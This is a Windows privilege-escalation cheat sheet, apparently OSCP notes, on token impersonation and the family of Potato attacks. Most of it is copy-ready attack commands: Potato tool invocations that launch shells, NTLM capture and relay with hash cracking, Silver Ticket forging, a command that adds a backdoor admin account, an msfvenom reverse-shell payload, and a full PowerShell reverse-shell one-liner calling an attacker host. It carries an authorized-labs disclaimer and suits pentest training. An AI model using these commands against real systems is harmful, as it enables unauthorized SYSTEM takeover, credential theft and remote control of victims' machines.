# Windows Access Tokens & Potato Attacks

OSCP quick reference for Windows token impersonation and Potato privilege escalation.

> **Public notebook:** Use placeholders such as `<ATTACKER_IP>` and `<CA_SERVER>`. Do not add lab flags, passwords, API keys, hostnames, or client data. Authorized testing and labs only.

---

## 1. Pre-Flight Checks

Check privileges, OS build, patch level, and running coercion services before picking a tool:

```cmd
whoami /priv
whoami
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
icacls C:\Windows\Temp\
```

Check optional services / patch level when needed:

```cmd
wmic qfe list | findstr 5022282
sc query spooler
sc query AppXSvc
sc query RasMan
sc query Schedule
query session
```

- **`SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` present** → use a Potato tool (common on IIS AppPool, MSSQL, and service accounts).
- **No `SeImpersonatePrivilege`** → check `LocalPotato` (missing `KB5022282`) or `CertPotato` (domain-joined + ADCS `Machine` template).
- Upload tools to `C:\Windows\Temp\` and verify execution with `whoami` before adding accounts or launching shells.

---

## 2. Quick Tool Selection

| Scenario / OS | Try First | Fallbacks |
|---|---|---|
| **Win10 1809+, Server 2019/2022, Win11** | **GodPotato** | PrintSpoofer → SigmaPotato → EfsPotato |
| **Win7–10 ≤1803, Server 2008/2012/2016** | **JuicyPotato** | PrintSpoofer → EfsPotato |
| **Print Spooler stopped** | **GodPotato** | PrintNotifyPotato → EfsPotato / PetitPotato → RasManPotato |
| **Unsure / hardened target** | **SweetPotato** | MultiPotato → CoercedPotato |
| **Target can reach attacker (TCP 135)** | **RoguePotato** | — |
| **Desktop Win10/11 (`AppXSvc` running)** | **AppxPotato** | GodPotato |
| **Domain + ADCS HTTP (`/certsrv/`)** | **ADCSCoercePotato** | — |
| **No `SeImpersonate` (`KB5022282` missing)** | **LocalPotato** | — |
| **No `SeImpersonate` (ADCS `Machine` template)** | **CertPotato** | — |
| **Already SYSTEM + active user session** | **RemotePotato0** | — |

---

## 3. Primary Tools (Try First)

### GodPotato

**Use on:** Win10 1809+, Server 2019/2022, Win11 (DCOM/RPC NTLM reflection; no CLSID or network needed).

```cmd
GodPotato.exe -cmd "cmd /c whoami"
```

```cmd
GodPotato.exe -cmd "cmd /c C:\Windows\Temp\shell.exe"
```

### PrintSpoofer

**Use on:** Win10 / Server 2016+ when the Print Spooler (`spooler`) is running.

```cmd
PrintSpoofer.exe -c "whoami"
```

```cmd
PrintSpoofer.exe -i -c cmd.exe
```

```cmd
PrintSpoofer.exe -c "C:\Windows\Temp\shell.exe"
```

> `CreateNamedPipe failed` means the Spooler is stopped — switch to **GodPotato** or **PrintNotifyPotato**.

### SweetPotato

**Use on:** Unknown/mixed builds; auto-tries Spooler, DCOM, and EFS.

```cmd
SweetPotato.exe -a "whoami"
```

```cmd
SweetPotato.exe -e EfsPotato -a "cmd /c whoami"
SweetPotato.exe -p nc.exe -a "<ATTACKER_IP> 4444 -e cmd" -e WinRM
```

- `-a`: command / arguments
- `-e`: force engine (`EfsPotato`, `PrintSpoofer`, `DCOM`, `WinRM`, `EfsRpc`)
- `-p`: payload binary

### EfsPotato / PetitPotato

**Use on:** Win10+ / Server 2016+ when Spooler is stopped and MS-EFSR RPC is open.

```cmd
EfsPotato.exe whoami
EfsPotato.exe "cmd /c C:\Windows\Temp\shell.exe"
```

```cmd
PetitPotato.exe -p "cmd /c whoami"
PetitPotato.exe -p "cmd /c C:\Windows\Temp\shell.exe"
```

> `EfsPotato` takes a positional command; `PetitPotato` uses `-p`.

### JuicyPotato & JuicyPotatoNG

**Use on:** Win7–10 ≤1803 and Server 2008/2012/2016 (`JuicyPotato`), or newer builds if CLSIDs are patched (`JuicyPotatoNG`).

```cmd
JuicyPotato.exe -t * -p cmd.exe -a "/c whoami" -l 9999 -c {CLSID}
JuicyPotato.exe -t * -p C:\Windows\Temp\shell.exe -l 9999 -c {CLSID}
```

```cmd
JuicyPotatoNG.exe -p C:\Windows\System32\cmd.exe -t * -l 1337
```

- `-t *`: try both token creation APIs
- `-c`: OS-specific SYSTEM CLSID (find with `GetCLSID.ps1` or the JuicyPotato repo)
- `-l`: local COM listener port

### RoguePotato

**Use on:** Win10 1809+ / Server 2016+ when local COM fails and the target can reach your attacker IP on TCP 135.

On attacker:

```bash
socat tcp-listen:135,reuseaddr,fork tcp:<VICTIM_IP>:9999
```

On target:

```cmd
RoguePotato.exe -r <ATTACKER_IP> -e "cmd /c whoami" -l 9999
RoguePotato.exe -r <ATTACKER_IP> -e "C:\Windows\Temp\shell.exe" -l 9999
```

---

## 4. Fallback & Niche Potatoes

Use these when the primary tools above are blocked or patched.

### PrintNotifyPotato — Spooler Stopped

Uses Print Notify RPC instead of `spoolsv.exe`.

```cmd
PrintNotifyPotato.exe -c "whoami"
```

### RasManPotato — Spooler & EFS Blocked

Uses RasMan RPC coercion. Requires `RasMan` to be running.

```cmd
sc query RasMan
RasManPotato.exe -c "whoami"
```

### SigmaPotato — Patched Server 2022 / Win11

Alternate RPC/COM coercion when GodPotato and PrintSpoofer fail.

```cmd
SigmaPotato.exe "cmd /c whoami"
```

### MultiPotato — Hardened / Unknown Targets

Tries multiple triggers (`EFSR`, `PetitPotam`, `Spooler`, `RasMan`, `SplitImpersonation`).

```cmd
MultiPotato.exe -t * -c "cmd /c whoami"
MultiPotato.exe -t * -p C:\Windows\Temp\shell.exe -v
MultiPotato.exe -t EfsPotato -p C:\Windows\Temp\shell.exe
```

### CoercedPotato — Spooler Hardened

Multiple RPC coercions (MS-EFSR, MS-RPRN) without requiring Spooler.

```cmd
CoercedPotato.exe -c whoami
CoercedPotato.exe -c "nc.exe <ATTACKER_IP> 4444 -e cmd"
```

### AppxPotato — Desktop Win10 / Win11

Coerces `AppXSvc` (usually absent on Windows Server).

```cmd
sc query AppXSvc
AppxPotato.exe "whoami"
```

### ADCSCoercePotato — Domain + ADCS HTTP

Coerces SYSTEM HTTP NTLM auth via `/certsrv/` (same surface as ESC8) and relays locally.

```cmd
whoami /fqdn
certutil -config - -ping
curl -v http://<CA_SERVER>/certsrv/
ADCSCoercePotato.exe -t <CA_SERVER> -c "cmd /c whoami"
```

> A `401` NTLM prompt from `/certsrv/` confirms the endpoint is exposed.

### Other Situational / Legacy Tools

| Tool | When to Use | Command |
|---|---|---|
| **CandyPotato** | Partial DCOM hardening (Win10/2019+) | `CandyPotato.exe -a "cmd /c whoami"` |
| **BravePotato** | DCOM fallback when GodPotato fails | `BravePotato.exe -c "cmd /c whoami"` |
| **DeadPotato** | Task Scheduler (`Schedule`) running | `DeadPotato.exe "whoami"` |
| **GenericPotato** | Custom SSRF/coercion listener (`HTTP` / `NamedPipe`) | `GenericPotato.exe -e HTTP -l 8000` |
| **RottenPotato** | Win7 / Server 2008 only (patched) | `RottenPotato.exe -t * -p C:\Windows\System32\cmd.exe` |

---

## 5. No SeImpersonate / ADCS / Lateral

### LocalPotato (CVE-2023-21746) — No `SeImpersonate`

Storage Broker COM NTLM reflection. Works if `KB5022282` (Jan 2023) is missing.

```cmd
wmic qfe list | findstr 5022282
LocalPotato.exe -i whoami
LocalPotato.exe -i "cmd /c C:\Windows\Temp\shell.exe"
```

### CertPotato (ADCS) — No `SeImpersonate`

Abuses a domain machine Kerberos ticket + ADCS `Machine` template to forge a Silver Ticket.

On target:

```powershell
.\Rubeus.exe tgtdeleg /nowrap
```

On attacker:

```bash
echo "<base64_ticket>" | base64 -d > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
export KRB5CCNAME=ticket.ccache
certipy req -k -target <CA_HOST> -ca <CA_NAME> -template Machine
certipy auth -pfx machine.pfx -no-save
impacket-ticketer -domain corp.local -domain-sid <SID> -spn "cifs/machine" -nthash <MACHINE_HASH> administrator
```

### RemotePotato0 — Post-SYSTEM Lateral Movement

Captures NTLMv2 from another logged-in user's session (e.g., a Domain Admin on RDP).

On target:

```cmd
query session
RemotePotato0.exe -m 0 -r <ATTACKER_IP> -x <ATTACKER_IP> -p 9998 -s 1
```

On attacker (capture or relay):

```bash
responder -I eth0 -v
```

```bash
ntlmrelayx.py -t ldap://<DC_IP> --no-http-server -smb2support
```

```bash
hashcat -m 5600 captured.hash /usr/share/wordlists/rockyou.txt
```

### Meterpreter Token Theft (`incognito`)

- **Delegate tokens**: interactive sessions (console, RDP).
- **Impersonate tokens**: non-interactive sessions (network drives, logon scripts).

```text
load incognito
list_tokens -u
impersonate_token ATTACKDEFENSE\\Administrator
getuid
```

---

## 6. Payloads & Cleanup

### Create Local Admin (Inline Command)

```cmd
cmd /c net user hacker Pass@123 /add && net localgroup administrators hacker /add
```

### Reverse Shell Binary (`msfvenom`)

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f exe -o shell.exe
```

### PowerShell Reverse Shell & Base64 UTF-16LE Encoder

```powershell
$c=New-Object Net.Sockets.TCPClient('<ATTACKER_IP>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length)}
```

```bash
echo -n '<PS_ONE_LINER>' | iconv -t UTF-16LE | base64 -w 0
```

### Cleanup

Confirm SYSTEM with `whoami` and `whoami /priv`. When finished, remove any added local users, uploaded binaries in `C:\Windows\Temp\`, and temporary listeners.

---

## References

- Yggdrasil — *Potato Privilege Escalation Techniques* (17 Sep 2026)
- [sn0x notes — Potato Attacks](https://sn0xs-organization.gitbook.io/notes/red-team-notes/windows-privilege-escalation/potato-attacks)
- **Historical (patched):** Hot Potato (2016, NBNS/WPAD + HTTP→SMB, MS16-075) and LonelyPotato (2017, `CreateProcessAsUser`).

### Tool Repositories

| Tool | Repository |
|---|---|
| RottenPotato | https://github.com/foxglovesec/RottenPotato |
| JuicyPotato / CLSIDs | https://github.com/ohpe/juicy-potato |
| RoguePotato | https://github.com/antonioCoco/RoguePotato |
| RemotePotato0 | https://github.com/antonioCoco/RemotePotato0 |
| PrintSpoofer | https://github.com/itm4n/PrintSpoofer |
| SweetPotato | https://github.com/CCob/SweetPotato |
| GodPotato | https://github.com/BeichenDream/GodPotato |
| EfsPotato | https://github.com/zcgonvh/EfsPotato |
| LocalPotato | https://github.com/decoder-it/LocalPotato |
| MultiPotato | https://github.com/S3cur3Th1sSh1t/MultiPotato |
| GenericPotato | https://github.com/micahvandeusen/GenericPotato |
| ADCSCoercePotato | https://github.com/decoder-it/adcscoercepotato |
| PetitPotam (original) | https://github.com/topotam/PetitPotam |
